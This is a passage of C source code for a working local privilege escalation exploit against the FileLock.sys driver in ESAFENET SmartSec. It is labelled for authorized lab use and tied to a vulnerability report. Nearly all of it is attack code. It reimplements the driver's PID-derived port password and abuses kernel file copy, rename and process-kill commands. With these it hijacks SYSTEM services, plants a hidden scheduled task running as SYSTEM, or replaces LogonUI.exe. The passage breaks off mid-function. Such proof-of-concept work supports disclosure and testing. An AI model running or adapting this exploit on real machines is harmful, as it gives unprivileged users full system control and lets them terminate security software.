/*
 * filelock_lpe.c - Local Privilege Escalation PoC for FileLock.sys
 * (ESAFENET "SmartSec" V1.0.240, SHA-256 3f4c8f8d...b8a353).
 * Weaponizes findings F1 (kernel file copy), F2 (kernel rename),
 * F3 (kernel process kill), F4 (broken port authentication) described in
 * ../../driver-security-report.md. FOR AUTHORIZED LAB USE ONLY.
 *
 * Primitives, all sent as a standard user on the NULL-DACL port \eFileLockPort:
 *   cmd 0x3a  kernel-context file copy: creates/overwrites any path, the
 *             ZwCreateFile calls run at PreviousMode KernelMode without
 *             OBJ_FORCE_ACCESS_CHECK, so DACLs are not consulted        [F1]
 *   cmd 0x54  kernel rename/move: source opened with DELETE from kernel,
 *             works even for a running image; not PID-gated at all      [F2]
 *   cmd 0x16  ZwOpenProcess(PROCESS_TERMINATE)+ZwTerminateProcess of any
 *             PID not in the driver's small deny list (csrss, svchost,
 *             winlogon, lsass, services, smss - security SW is not)     [F3]
 *   cmd 0x0a  takes over the only caller gate: the "password" is a fixed
 *             arithmetic function of the PID, no secret input           [F4]
 *
 * Escalation chain, method=service (default):
 *   1. Pick a third-party AUTO_START service that is RUNNING as SYSTEM,
 *      is not on the kill deny list, and has a "Restart the Service"
 *      recovery action (the vendor's own DLP service is preferred).
 *   2. cmd 0x54: move the service image out to %TEMP% (backed up).
 *   3. cmd 0x3a: kernel-copy our payload image into the vacated path.
 *   4. cmd 0x16: kill the old service process. The SCM recovery action
 *      restarts the service -> payload.exe runs as SYSTEM and pops a
 *      SYSTEM cmd.exe on the active console session.
 *   5. Verify the proof file (token SID S-1-5-18) and move the original
 *      service image back with two more kernel renames.
 *
 * Fallback, method=task: kernel-copy a task-definition XML into
 * %windir%\System32\Tasks; Task Scheduler registers it and runs the
 * payload as SYSTEM (S-1-5-18 principal). --kill-schedule additionally
 * kills the svchost hosting Schedule (cmd 0x16) to force re-registration.
 *
 * Microsoft binaries under %windir% are never touched (service method
 * rejects windir paths; task method only drops a new file in Tasks\).
 *
 * Build (Linux host, MinGW-w64):
 *   x86_64-w64-mingw32-gcc -O2 -Wall -municode -o filelock_lpe.exe     filelock_lpe.c     -lfltlib -ladvapi32
 *   x86_64-w64-mingw32-gcc -O2 -Wall          -o filelock_payload.exe  payload_exe.c      -ladvapi32
 *
 * Usage on the lab VM, in a cmd.exe from a STANDARD (non-elevated) user:
 *   filelock_lpe.exe --list                     enumerate candidates only (no driver msgs)
 *   filelock_lpe.exe                            full chain, method=auto
 *   filelock_lpe.exe --method service --service FooSvc --timeout 300
 *   filelock_lpe.exe --method task --kill-schedule
 *   filelock_lpe.exe --no-restore               leave payload image in place
 * See README.md for cleanup. Sends no delete commands. cmd 0x0a/0x0b
 * temporarily replace and then clear the vendor service's PID gate
 * registration: restart the vendor service (or reboot) to restore it.
 */
#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <winsvc.h>
#include <fltuser.h>
#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>
#include <string.h>
#include <wchar.h>

/* Embedded SYSTEM payload. The Makefile generates this header with
 *     xxd -i filelock_payload.exe > payload.h
 * so a lone filelock_lpe.exe already carries its payload (dropped to
 * %TEMP%\fl_payload_<pid>.exe at run time). The __has_include guard keeps
 * a bare gcc command line working before the header exists. */
#if defined(__has_include) && __has_include("payload.h")
#  include "payload.h"
#  define HAVE_EMBEDDED_PAYLOAD 1
#endif

#define PORT_NAME        L"\\eFileLockPort"
#define CMD_START_REL    0x0a
#define CMD_STOP_REL     0x0b
#define CMD_KILL         0x16
#define CMD_COPY_FILE    0x3a
#define CMD_RENAME_FILE  0x54
#define PATH_CCH         0x400            /* wchar[0x400] per path field */

#pragma pack(push, 1)
typedef struct {                           /* layout from case 0x3ed1e0 / 0x3ed27d */
    int32_t  cmd;                          /* +0x000 */
    int32_t  pad;                          /* +0x004 */
    wchar_t  path1[PATH_CCH];              /* +0x008 src / existing file (NT path) */
    wchar_t  path2[PATH_CCH];              /* +0x808 dst / new name (NT path) */
    uint32_t flag;                         /* +0x1008 0x3a: delete src; 0x54: replace */
} FL_FILE_MSG;                             /* 0x100c, driver checks >= 0x1004 */
typedef struct {                           /* case 0x3ec1a3 */
    int32_t  cmd;
    int32_t  pad;
    uint32_t pid;                          /* +0x008 */
    uint32_t password;                     /* +0x00c */
} FL_RELATE_MSG;
typedef struct {                           /* case 0x3ed02a, needs len >= 12 */
    int32_t  cmd;
    int32_t  pad;
    uint32_t pid;                          /* +0x008 */
    uint32_t rsvd;
} FL_KILL_MSG;
#pragma pack(pop)

_Static_assert(sizeof(FL_FILE_MSG)    == 0x100c, "file msg layout");
_Static_assert(sizeof(FL_RELATE_MSG)  == 0x10,   "relate msg layout");
_Static_assert(sizeof(FL_KILL_MSG)    == 0x10,   "kill msg layout");

/* ----------------- shared types and forward declarations ---------------- */

typedef struct {
    wchar_t name[260];
    wchar_t exe[MAX_PATH];
    DWORD   pid;
    int     vendor;               /* looks like the Esafenet DLP stack */
} CAND;

static int     g_gate_taken = 0;              /* sent cmd 0x0a; send 0x0b at exit */
static wchar_t g_proof[MAX_PATH] = L"";       /* payload proof file (shared w/ payload) */

static HRESULT send_msg(HANDLE port, void *msg, DWORD len);
static HRESULT take_gate(HANDLE port);
static HRESULT gate_send(HANDLE port, void *msg, DWORD len);
static HRESULT fl_copy(HANDLE port, const wchar_t *src, const wchar_t *dst);
static HRESULT fl_move(HANDLE port, const wchar_t *existing, const wchar_t *newname, int replace);
static HRESULT fl_kill(HANDLE port, uint32_t pid);
static void    restore_exe(HANDLE port, const wchar_t *exe, const wchar_t *bak);
static int     wait_proof(int timeout_s, const char *oldproof);
static int     proc_alive(DWORD pid);
static int     is_nt_status(HRESULT hr, uint32_t st);
static DWORD   get_svc_pid(SC_HANDLE scm, const wchar_t *name);
static int     eval_service(SC_HANDLE scm, const wchar_t *name, CAND *c, int relaxed);
static int     recovery_restores(SC_HANDLE s);
static int     pick_candidates(SC_HANDLE scm, CAND *out, int maxc);
static int     hijack_service(HANDLE port, CAND *c, const wchar_t *payload,
                              int timeout_s, int do_restore);
static int     method_task(HANDLE port, const wchar_t *payload, int timeout_s, int kill_schedule);
static int     method_logonui(HANDLE port, const wchar_t *payload);
static void    release_gate(HANDLE port);
static int     wtoansi(const wchar_t *w, char *a, int cb);

/* StartRelate "password", transcribed from fcn.0003d720 (0x3d773..0x3d8c6).
 * ESIL-verified against the driver's own instructions (report F4). */
static uint32_t relate_password(uint32_t pid)
{
    uint32_t r13 = pid, ebp = 0x450e, esi, ebx, edi, r12, ecx, r8, eax;
    int32_t edx;
    esi = ((r13 + 0x450e) ^ 0xfffff6fdu) | 0x56b4;
    esi += 0x1221;
    ebx = r13 & ebp;
    edi = 0x122u << (r13 & 31);
    r12 = 0x123u - ((((esi - 0x50) & 0x202) | 0xe90f4));
    ebx = (ebx ^ r12) | 0x13bb;
    ebp -= ebx;
    ecx = ebp - r13;
    r8  = ebp * 18;
    edx = (int32_t)(((int64_t)(int32_t)r8 * 0x2aaaaaabLL) >> 32);
    edx >>= 2;
    edx += (int32_t)((uint32_t)edx >> 31);
    r8 -= (uint32_t)edx * 24;
    eax = (ebp + r13 + 0xb9) & 0x122;
    r8  = ((r8 & 0x110) ^ eax) & esi;
    r8 ^= ebp + 0x119;
    r8 |= (ecx + 0x122) & (ebp - 0x1165);
    r8 |= (ebp + 0x1055) & edi & r12;
    return r8;
}

static int selftest(void)
{
    static const uint32_t v[][2] = {
        {4, 0xed26c}, {1234, 0xecfea}, {5678, 0xefe6e}, {99999, 0xecfee}, {31337, 0xf9a68}};
    for (size_t i = 0; i < sizeof v / sizeof v[0]; i++)
        if (relate_password(v[i][0]) != v[i][1]) {
            wprintf(L"[-] password self-test FAILED for pid %u\n", v[i][0]);
            return 0;
        }
    wprintf(L"[+] StartRelate password self-test ok (F4)\n");
    return 1;
}

/* --------------------------------------------------------------- paths ---- */

/* proof helpers, defined further below */
static void setup_proof_path(void);
static int  read_proof(char *out, size_t cb);
static int  proof_ok(const char *cur, const char *old);

static int to_nt_path(const wchar_t *win, wchar_t *out, size_t cch)
{
    wchar_t full[MAX_PATH];
    DWORD n = GetFullPathNameW(win, MAX_PATH, full, NULL);
    if (n == 0 || n >= MAX_PATH) return 0;
    return _snwprintf(out, cch, L"\\??\\%ls", full) > 0 && wcslen(out) < cch - 1;
}

static const wchar_t *basename_w(const wchar_t *p)
{
    const wchar_t *b = wcsrchr(p, L'\\');
    return b ? b + 1 : p;
}

static int denylisted_image(const wchar_t *exe)
{
    static const wchar_t *deny[] = {
        L"csrss.exe", L"svchost.exe", L"winlogon.exe",
        L"lsass.exe", L"services.exe", L"smss.exe" };
    const wchar_t *b = basename_w(exe);
    for (size_t i = 0; i < sizeof deny / sizeof deny[0]; i++)
        if (_wcsicmp(b, deny[i]) == 0)
            return 1;
    return 0;                                  /* driver deny list (F3) */
}

static int under_windir(const wchar_t *p)
{
    wchar_t wd[MAX_PATH] = L"";
    if (!GetEnvironmentVariableW(L"SystemRoot", wd, MAX_PATH))
        wcscpy(wd, L"C:\\Windows");
    CharLowerW(wd);
    wchar_t tmp[MAX_PATH];
    wcscpy(tmp, p);
    CharLowerW(tmp);
    return _wcsnicmp(tmp, wd, wcslen(wd)) == 0;
}

static int has_exe_ext(const wchar_t *p)
{
    const wchar_t *dot = wcsrchr(p, L'.');
    return dot && _wcsicmp(dot, L".exe") == 0;
}

/* Strip quotes / trailing arguments from QueryServiceConfig binary path. */
static void clean_binpath(const wchar_t *in, wchar_t *out, size_t cch)
{
    wchar_t t[MAX_PATH * 2];
    const wchar_t *p = in;
    size_t i = 0, n;

    if (*p == L'"') {
        p++;
        while (*p && *p != L'"' && i < sizeof t / sizeof t[0] - 1)
            t[i++] = *p++;
        t[i] = 0;
    } else {
        const wchar_t *sp = wcschr(p, L' ');
        const wchar_t *dot = wcsstr(p, L".exe");
        if (dot && (!sp || dot < sp))
            n = (size_t)(dot - p) + 4;
        else if (sp)
            n = (size_t)(sp - p);
        else
            n = wcslen(p);
        if (n > sizeof t / sizeof t[0] - 1) n = sizeof t / sizeof t[0] - 1;
        memcpy(t, p, n * sizeof(wchar_t));
        t[n] = 0;
    }
    wchar_t full[MAX_PATH];
    if (GetFullPathNameW(t, MAX_PATH, full, NULL) && wcslen(full) < cch)
        wcscpy(out, full);
    else
        wcscpy(out, t);
}

static int pick_candidates(SC_HANDLE scm, CAND *out, int maxc)
{
    int n = 0;
    DWORD count = 0, resume = 0, need = 0;
    uint8_t *buf = NULL;
    DWORD bufsize = 96 * 1024;

    for (;;) {
        free(buf);
        buf = (uint8_t *)malloc(bufsize);
        if (!buf) return n;
        BOOL ok = EnumServicesStatusExW(scm, SC_ENUM_PROCESS_INFO,
                                        SERVICE_WIN32, 0x7 /* SERVICE_STATE_ALL */,
                                        (LPBYTE)buf,
                                        bufsize, &need, &count, &resume, NULL);
        if (!ok && GetLastError() != ERROR_MORE_DATA)
            break;
        ENUM_SERVICE_STATUS_PROCESSW *e = (ENUM_SERVICE_STATUS_PROCESSW *)(void *)buf;
        for (DWORD i = 0; i < count && n < maxc; i++) {
            CAND c;
            if (eval_service(scm, e[i].lpServiceName, &c, 0)) {
                int pos = c.vendor ? 0 : n;        /* keep vendor hits at the front */
                if (c.vendor && n > 0)
                    memmove(&out[1], &out[0], (size_t)n * sizeof(CAND));
                out[pos] = c;
                n++;
            }
        }
        if (ok) break;
        bufsize = need + 16 * 1024;
    }
    free(buf);
    return n;
}

/* ------------------------------------------------------- restore helper ---- */

static void restore_exe(HANDLE port, const wchar_t *exe, const wchar_t *bak)
{
    wchar_t temp[MAX_PATH], junk[MAX_PATH];
    if (!GetTempPathW(MAX_PATH, temp)) return;
    _snwprintf(junk, MAX_PATH, L"%sfl_junk_%lu.bin", temp, GetTickCount());

    if (GetFileAttributesW(exe) != INVALID_FILE_ATTRIBUTES) {
        /* move the (possibly running) payload image aside; kernel rename
         * works on running images because the section holds delete-share */
        if (FAILED(fl_move(port, exe, junk, 0))) {
            wprintf(L"[-] restore: could not move %ls aside (error state?)\n", exe);
            return;
        }
    }
    if (SUCCEEDED(fl_move(port, bak, exe, 0)))
        wprintf(L"[+] original image restored to %ls (restart the service to run it)\n", exe);
    else
        wprintf(L"[-] restore FAILED; original backup kept at %ls\n", bak);
}

/* ------------------------------------------------- method=service chain ---- */

static int wait_proof(int timeout_s, const char *oldproof)
{
    ULONGLONG deadline = GetTickCount64() + (ULONGLONG)timeout_s * 1000ull;
    char cur[512];
    int ticks = 0;
    while (GetTickCount64() < deadline) {
        Sleep(2000);
        if (read_proof(cur, sizeof cur) && proof_ok(cur, oldproof))
            return 1;
        if ((++ticks % 5) == 0)
            wprintf(L"[.] waiting for SYSTEM proof ... %d s left\n", (ticks * 2) / 1);
    }
    (void)read_proof(cur, sizeof cur);
    return 0;
}

static int hijack_service(HANDLE port, CAND *c, const wchar_t *payload,
                          int timeout_s, int do_restore)
{
    wchar_t temp[MAX_PATH], bak[MAX_PATH];
    char oldproof[512];
    HRESULT hr;

    if (!GetTempPathW(MAX_PATH, temp)) return -1;
    _snwprintf(bak, MAX_PATH, L"%sfl_bak_%lu.exe", temp, GetCurrentProcessId());
    if (GetFileAttributesW(bak) != INVALID_FILE_ATTRIBUTES) {
        wprintf(L"[-] backup %ls already exists; delete it first\n", bak);
        return -1;
    }

    wprintf(L"\n[*] target service \"%ls\" pid=%lu\n    image %ls\n", c->name, c->pid, c->exe);

    /* 1. move the service image out (cmd 0x54, ungateable by design - F2) */
    wprintf(L"[*] cmd 0x54 move-out: image -> %ls\n", bak);
    hr = fl_move(port, c->exe, bak, 0);
    if (FAILED(hr)) {
        wprintf(L"[-] move-out failed 0x%08lx (locked or target-dir check)\n", (unsigned long)hr);
        return -1;
    }
    if (GetFileAttributesW(c->exe) != INVALID_FILE_ATTRIBUTES) {
        wprintf(L"[-] image path still present after rename; aborting\n");
        fl_move(port, bak, c->exe, 1);
        return -1;
    }
    wprintf(L"[+] service image is now under our control at %ls\n", bak);

    /* 2. plant our payload (cmd 0x3a - F1, gate via F4 if needed) */
    wprintf(L"[*] cmd 0x3a plant: %ls -> image path\n", payload);
    hr = fl_copy(port, payload, c->exe);
    if (FAILED(hr)) {
        wprintf(L"[-] plant failed 0x%08lx; restoring original\n", (unsigned long)hr);
        fl_move(port, bak, c->exe, 1);
        return -1;
    }
    wprintf(L"[+] payload written to the service image path in kernel context\n");

    /* 3. kill the running process; SCM recovery restarts -> payload as SYSTEM */
    read_proof(oldproof, sizeof oldproof);
    wprintf(L"[*] cmd 0x16 kill pid=%lu (%ls); relying on SCM restart action\n",
            c->pid, basename_w(c->exe));
    hr = fl_kill(port, c->pid);
    wprintf(L"[*] cmd 0x16 returned 0x%08lx\n", (unsigned long)hr);
    if (FAILED(hr)) {
        wprintf(L"[-] kill refused (deny-list entry in driver table?); restoring\n");
        wchar_t temp2[MAX_PATH], junk[MAX_PATH];
        if (GetTempPathW(MAX_PATH, temp2)) {
            _snwprintf(junk, MAX_PATH, L"%sfl_junk_%lu.bin", temp2, GetTickCount());
            fl_move(port, c->exe, junk, 1);    /* planted payload -> junk */
        }
        fl_move(port, bak, c->exe, 1);          /* original backup back */
        return -1;
    }
    for (int i = 0; i < 20 && proc_alive(c->pid); i++) Sleep(500);
    if (proc_alive(c->pid))
        wprintf(L"[!] old process still alive; kill may have been swallowed\n");

    /* 4. wait for the payload to prove SYSTEM */
    int win = wait_proof(timeout_s, oldproof);

    if (win) {
        char cur[512];
        read_proof(cur, sizeof cur);
        wprintf(L"\n[+] SUCCESS: payload executed with SYSTEM rights. Proof:\n");
        wchar_t w[1024];
        MultiByteToWideChar(CP_ACP, 0, cur, -1, w, 1024);
        wprintf(L"%ls\n", w);
    } else {
        wprintf(L"[-] no SYSTEM proof within %d s (SCM did not restart the service?)\n", timeout_s);
    }

    /* 5. restore the original service image (payload keeps running) */
    if (do_restore) restore_exe(port, c->exe, bak);
    else            wprintf(L"[!] --no-restore: payload remains at %ls\n", c->exe);
    return win ? 1 : 0;
}
/* Payload writes %PUBLIC%\fl_lpe_proof.txt containing "sid=S-1-5-18" plus a
 * per-run nonce; success = file changed and contains the SYSTEM SID.        */

static void setup_proof_path(void)
{
    wchar_t pub[MAX_PATH] = L"";
    if (!GetEnvironmentVariableW(L"PUBLIC", pub, MAX_PATH) || !wcslen(pub))
        wcscpy(pub, L"C:\\Users\\Public");
    _snwprintf(g_proof, MAX_PATH, L"%ls\\fl_lpe_proof.txt", pub);
}

static int read_proof(char *out, size_t cb)   /* 0 = absent/unreadable */
{
    out[0] = 0;
    FILE *f = _wfopen(g_proof, L"rb");
    if (!f) return 0;
    size_t n = fread(out, 1, cb - 1, f);
    out[n] = 0;
    fclose(f);
    return 1;
}

static int proof_ok(const char *cur, const char *old)
{
    return cur[0] != 0 && strstr(cur, "S-1-5-18") != NULL && strcmp(cur, old) != 0;
}

/* --------------------------------------------------- method=task chain ---- */
/* Kernel-copy (cmd 0x3a) a task definition into %windir%\System32\Tasks.
 * The Task Scheduler engine registers new files there and runs the action
 * as the S-1-5-18 principal. --kill-schedule forces re-registration by
 * killing the svchost that hosts Schedule (disruptive, lab only).        */

static const char TASK_XML[] =
    "<?xml version=\"1.0\" encoding=\"UTF-16\"?>\r\n"
    "<Task version=\"1.2\" xmlns=\"http://schemas.microsoft.com/windows/2004/02/mit/task\">\r\n"
    "  <RegistrationInfo>\r\n"
    "    <Date>2000-01-01T00:00:00</Date>\r\n"
    "    <Author>filelock-lpe-poc</Author>\r\n"
    "    <Description>FileLock.sys LPE PoC test task (delete me)</Description>\r\n"
    "  </RegistrationInfo>\r\n"
    "  <Triggers>\r\n"
    "    <TimeTrigger>\r\n"
    "      <StartBoundary>2000-01-01T00:00:00</StartBoundary>\r\n"
    "      <Enabled>true</Enabled>\r\n"
    "      <Repetition>\r\n"
    "        <Interval>PT1M</Interval>\r\n"
    "        <Duration>P9999D</Duration>\r\n"
    "        <StopAtDurationEnd>false</StopAtDurationEnd>\r\n"
    "      </Repetition>\r\n"
    "    </TimeTrigger>\r\n"
    "    <BootTrigger>\r\n"
    "      <Enabled>true</Enabled>\r\n"
    "    </BootTrigger>\r\n"
    "  </Triggers>\r\n"
    "  <Settings>\r\n"
    "    <MultipleInstancesPolicy>IgnoreNew</MultipleInstancesPolicy>\r\n"
    "    <DisallowStartIfOnBatteries>false</DisallowStartIfOnBatteries>\r\n"
    "    <StopIfGoingOnBatteries>false</StopIfGoingOnBatteries>\r\n"
    "    <AllowHardTerminate>true</AllowHardTerminate>\r\n"
    "    <StartWhenAvailable>true</StartWhenAvailable>\r\n"
    "    <Enabled>true</Enabled>\r\n"
    "    <Hidden>true</Hidden>\r\n"
    "    <RunOnlyIfIdle>false</RunOnlyIfIdle>\r\n"
    "    <ExecutionTimeLimit>PT0S</ExecutionTimeLimit>\r\n"
    "    <Priority>7</Priority>\r\n"
    "  </Settings>\r\n"
    "  <Principals>\r\n"
    "    <Principal id=\"Author\">\r\n"
    "      <UserId>S-1-5-18</UserId>\r\n"
    /* no LogonType: the XML schema enumeration only allows S4U/Password/
       InteractiveToken/InteractiveTokenOrPassword; ServiceAccount is a
       COM-API-only value. The engine infers service-account logon from
       the built-in S-1-5-18 UserId, exactly like on-disk SYSTEM tasks. */
    "      <RunLevel>HighestAvailable</RunLevel>\r\n"
    "    </Principal>\r\n"
    "  </Principals>\r\n"
    "  <Actions Context=\"Author\">\r\n"
    "    <Exec>\r\n"
    "      <Command>%s</Command>\r\n"
    "    </Exec>\r\n"
    "  </Actions>\r\n"
    "</Task>\r\n";

static int wtoansi(const wchar_t *w, char *a, int cb)
{
    return WideCharToMultiByte(CP_ACP, 0, w, -1, a, cb, NULL, NULL);
}

/* Write the ASCII-rendered task XML as UTF-16LE + BOM, exactly like the
 * task files on disk. The MSXML parser used by the taskschd.msc importer
 * AND by the service-start rescan validates the declared encoding
 * against the byte stream; a mismatch is rejected with
 * "unable to switch the encoding" (error 1,40), so the declaration and
 * the actual bytes must agree. The declaration in TASK_XML above and the
 * writer below are intentionally kept in lockstep. */
static int write_task_xml(const char *xml_ascii, const char *pathA)
{
    wchar_t w[4096];
    int n = MultiByteToWideChar(CP_ACP, 0, xml_ascii, -1, w, 4096);
    if (n <= 1) return 0;
    FILE *f = fopen(pathA, "wb");
    if (!f) return 0;
    if (fwrite("\xff\xfe", 1, 2, f) != 2) { fclose(f); return 0; }   /* BOM */
    if (fwrite(w, 2, (size_t)(n - 1), f) != (size_t)(n - 1)) { fclose(f); return 0; }
    return fclose(f) == 0;
}

static int build_task_xml(const wchar_t *cmd_path, char *xml, size_t cch)
{
    char cmdA[MAX_PATH];
    if (!wtoansi(cmd_path, cmdA, sizeof cmdA) || strlen(cmdA) > 200)
        return 0;                       /* schema pathType limit is 260 anyway */
    _snprintf(xml, cch, TASK_XML, cmdA);
    return strlen(xml) > 200;
}

static int method_task(HANDLE port, const wchar_t *payload, int timeout_s, int kill_schedule)
{
    wchar_t pub[MAX_PATH], staged[MAX_PATH], temp[MAX_PATH], tmpxml[MAX_PATH];
    wchar_t dst[MAX_PATH], sysroot[MAX_PATH], junk[MAX_PATH], njunk[MAX_PATH];
    wchar_t nt_src[MAX_PATH], nt_dst[MAX_PATH];
    char xml[4096], oldproof[512], cur[512];
    HRESULT hr;
    int win;

    if (!GetEnvironmentVariableW(L"PUBLIC", pub, MAX_PATH) || !wcslen(pub))
        wcscpy(pub, L"C:\\Users\\Public");
    _snwprintf(staged, MAX_PATH, L"%ls\\fl_payload_%lu.exe", pub, GetCurrentProcessId());
    if (!CopyFileW(payload, staged, TRUE) && GetLastError() != ERROR_ALREADY_EXISTS) {
        wprintf(L"[!] staging to Public failed (err %lu); executing payload in place\n",
                GetLastError());
        wcscpy(staged, payload);
    }
    if (!build_task_xml(staged, xml, sizeof xml)) return -1;
    if (!GetTempPathW(MAX_PATH, temp)) return -1;
    _snwprintf(tmpxml, MAX_PATH, L"%sfl_lpe_task_%lu.xml", temp, GetCurrentProcessId());
    char tmpA[MAX_PATH];
    if (!wtoansi(tmpxml, tmpA, sizeof tmpA)) return -1;
    if (!write_task_xml(xml, tmpA)) { wprintf(L"[-] cannot write temp task xml\n"); return -1; }

    if (!GetEnvironmentVariableW(L"SystemRoot", sysroot, MAX_PATH) || !wcslen(sysroot))
        wcscpy(sysroot, L"C:\\Windows");
    _snwprintf(dst, MAX_PATH, L"%ls\\System32\\Tasks\\flLpe_%lu.xml", sysroot, GetCurrentProcessId());

    read_proof(oldproof, sizeof oldproof);
    if (!to_nt_path(tmpxml, nt_src, MAX_PATH) || !to_nt_path(dst, nt_dst, MAX_PATH)) {
        remove(tmpA);
        return -1;
    }

    wprintf(L"[*] cmd 0x3a drop task definition: %ls\n", dst);
    hr = fl_copy(port, nt_src, nt_dst);
    remove(tmpA);
    if (FAILED(hr)) {
        wprintf(L"[-] task xml drop failed 0x%08lx\n", (unsigned long)hr);
        return -1;
    }
    wprintf(L"[+] task definition planted in System32\\Tasks (kernel write, F1)\n");
    if (GetFileAttributesW(dst) == INVALID_FILE_ATTRIBUTES)
        wprintf(L"[!] dropped file not visible to this user (unexpected)\n");

    /* The Task Scheduler engine only IMPORTS files from Tasks\\ when the
     * Schedule service starts: it never registers unknown dropped files
     * while running (verified in lab).  Our overdue TimeTrigger +
     * StartWhenAvailable then fires within seconds of that rescan.
     * Force the rescan if - and only if - Schedule is configured to
     * restart itself after our kill; otherwise a kill would take the
     * scheduler down until reboot.                                */
    int killed_forces_rescan = 0;
    {
        SC_HANDLE scm = OpenSCManagerW(NULL, NULL, SC_MANAGER_CONNECT);
        if (scm) {
            SC_HANDLE s = OpenServiceW(scm, L"Schedule",
                                       SERVICE_QUERY_CONFIG | SERVICE_QUERY_STATUS);
            int will_restart = s ? recovery_restores(s) : 0;
            if (s) CloseServiceHandle(s);
            DWORD pid = get_svc_pid(scm, L"Schedule");
            CloseServiceHandle(scm);
            if (pid && will_restart) {
                wprintf(L"[!] Schedule has restart-on-failure; killing host pid=%lu to\n"
                        L"    force the service restart that re-registers the task\n", pid);
                hr = fl_kill(port, pid);
                wprintf(L"[*] cmd 0x16 returned 0x%08lx\n", (unsigned long)hr);
                killed_forces_rescan = 1;
            } else if (pid && kill_schedule) {
                wprintf(L"[!] Schedule lacks restart-on-failure; --kill-schedule was\n"
                        L"    requested anyway: scheduler stays down until it is started\n"
                        L"    again (reboot). Lab use only.\n");
                hr = fl_kill(port, pid);
                wprintf(L"[*] cmd 0x16 returned 0x%08lx\n", (unsigned long)hr);
                killed_forces_rescan = 1;
            } else if (pid) {
                wprintf(L"[i] Schedule has no restart-on-failure recovery here, so we do not\n"
                        L"    kill it. The dropped task registers on the next Schedule start:\n"
                        L"      reboot the VM, or run as admin:  Restart-Service Schedule\n"
                        L"    then verify with:  filelock_lpe.exe --check\n");
            } else {
                wprintf(L"[-] Schedule service PID not found\n");
            }
        }
    }

    win = wait_proof(timeout_s, oldproof);
    if (win) {
        read_proof(cur, sizeof cur);
        wprintf(L"\n[+] SUCCESS: task ran payload with SYSTEM rights. Proof:\n");
        wchar_t w[1024];
        MultiByteToWideChar(CP_ACP, 0, cur, -1, w, 1024);
        wprintf(L"%ls\n", w);
    } else if (killed_forces_rescan) {
        wprintf(L"[-] no SYSTEM proof within %d s even after the forced Schedule restart.\n"
                L"    Check: does the task now appear in Task Scheduler or\n"
                L"    'schtasks /query /tn flLpe_%lu' ? If yes, the XML was rejected at\n"
                L"    import; report the schema error. If no, the rescan missed it.\n",
                timeout_s, GetCurrentProcessId());
    } else {
        wprintf(L"[-] no SYSTEM proof within %d s. Registration needs a Schedule restart;\n"
                L"    reboot (or restart the service as admin) and run --check.\n", timeout_s);
    }

    /* If the engine never picked the file up, move it back out so the drop
     * leaves no trace.  If it DID run (task registered), keep the file:
     * removing it now would orphan the task-cache entry.  Delete the
     * registration as SYSTEM with:  schtasks /delete /tn <name> /f      */
    if (!win) {
        _snwprintf(junk, MAX_PATH, L"%sfl_task_del_%lu.xml", temp, GetTickCount());
        if (to_nt_path(dst, nt_dst, MAX_PATH) && to_nt_path(junk, njunk, MAX_PATH)) {
            if (SUCCEEDED(fl_move(port, nt_dst, njunk, 0))) {
                DeleteFileW(junk);
                wprintf(L"[+] moved the dropped task file back out of Tasks\\\n");
            } else
                wprintf(L"[!] could not move back the dropped task file %ls\n", dst);
        }
    } else {
        wprintf(L"[i] leaving %ls in place (task is registered; task-cache would\n"
                L"    be orphaned if we removed it now). Cleanup as SYSTEM:\n"
                L"    schtasks /delete /tn \"flLpe_%lu.xml\" /f\n", dst, GetCurrentProcessId());
    }
    return win;
}

/* ------------------------------------------------- method=logonui chain ---- */
/* Replace %SystemRoot%\System32\LogonUI.exe and log the user off. Winlogon
 * launches LogonUI.exe AS SYSTEM whenever the Welcome/lock screen is shown,
 * so after ExitWindowsEx the replaced image runs with SYSTEM rights at once.
 * The user-mode PoC cannot survive its own logoff, therefore it writes a
 * restore-job file and the payload (now running as SYSTEM) renames the real
 * LogonUI back through the same vulnerable port - the lab VM self-heals.
 * Returns:  1 = logoff triggered (verify after re-login with --check)
 *            0 = setup failed before staging; caller may fall back
 *            2 = staged but logoff could not be triggered - log off manually */
static int method_logonui(HANDLE port, const wchar_t *payload)
{
    wchar_t sysroot[MAX_PATH], lui[MAX_PATH], pub[MAX_PATH], bak[MAX_PATH];
    wchar_t job[MAX_PATH], junk[MAX_PATH];
    char jobA[MAX_PATH], jobtxt[4 * (MAX_PATH + 16) + 256];
    int jn;
    HRESULT hr;

    if (!GetEnvironmentVariableW(L"SystemRoot", sysroot, MAX_PATH) || !wcslen(sysroot))
        wcscpy(sysroot, L"C:\\Windows");
    _snwprintf(lui, MAX_PATH, L"%ls\\System32\\LogonUI.exe", sysroot);
    if (GetFileAttributesW(lui) == INVALID_FILE_ATTRIBUTES) {
        wprintf(L"[-] %ls not found (old Windows build?); falling back\n", lui);
        return 0;
    }

    if (!GetEnvironmentVariableW(L"PUBLIC", pub, MAX_PATH) || !wcslen(pub))
        wcscpy(pub, L"C:\\Users\\Public");
    _snwprintf(bak,  MAX_PATH, L"%ls\\fl_logonui_bak.exe", pub);
    _snwprintf(job,  MAX_PATH, L"%ls\\fl_lpe_job.ini",     pub);
    _snwprintf(junk, MAX_PATH, L"%ls\\fl_logonui_old.exe", pub);

    wprintf(L"\n[*] method=logonui: replacing %ls\n"
            L"    [!] this overwrites a Microsoft OS binary in the lab VM.\n"
            L"        Winlogon spawns the replacement as SYSTEM at the Welcome\n"
            L"        screen; the payload then restores the original file.\n", lui);

    if (GetFileAttributesW(bak) != INVALID_FILE_ATTRIBUTES) {
        wprintf(L"[-] backup %ls already exists; a previous attempt is unrestored.\n"
                L"    restore manually first: move it back to %ls\n", bak, lui);
        return 0;
    }
    /* remove leftovers of a previous run so the payload's replace=0 renames
     * onto these paths cannot collide */
    DeleteFileW(job);
    DeleteFileW(junk);

    /* 1. restore job FIRST: once the swap happens this process is gone at
     *    the logoff, and the payload running as SYSTEM executes this file */
    jn = _snprintf(jobtxt, sizeof jobtxt,
                   "# filelock_lpe method=logonui restore job (processed by the payload\n"
                   "# as SYSTEM via the driver's kernel renames; deleted afterwards)\n"
                   "REN1_SRC=%ls\nREN1_DST=%ls\nREN2_SRC=%ls\nREN2_DST=%ls\n",
                   lui, junk, bak, lui);
    if (jn < 0 || jn >= (int)sizeof jobtxt) {     /* _snprintf: no NUL on truncation */
        wprintf(L"[-] restore job would be truncated; not staging\n");
        return 0;
    }
    if (!wtoansi(job, jobA, sizeof jobA)) return 0;
    FILE *jf = fopen(jobA, "wb");
    if (!jf) { wprintf(L"[-] cannot write restore job %hs\n", jobA); return 0; }
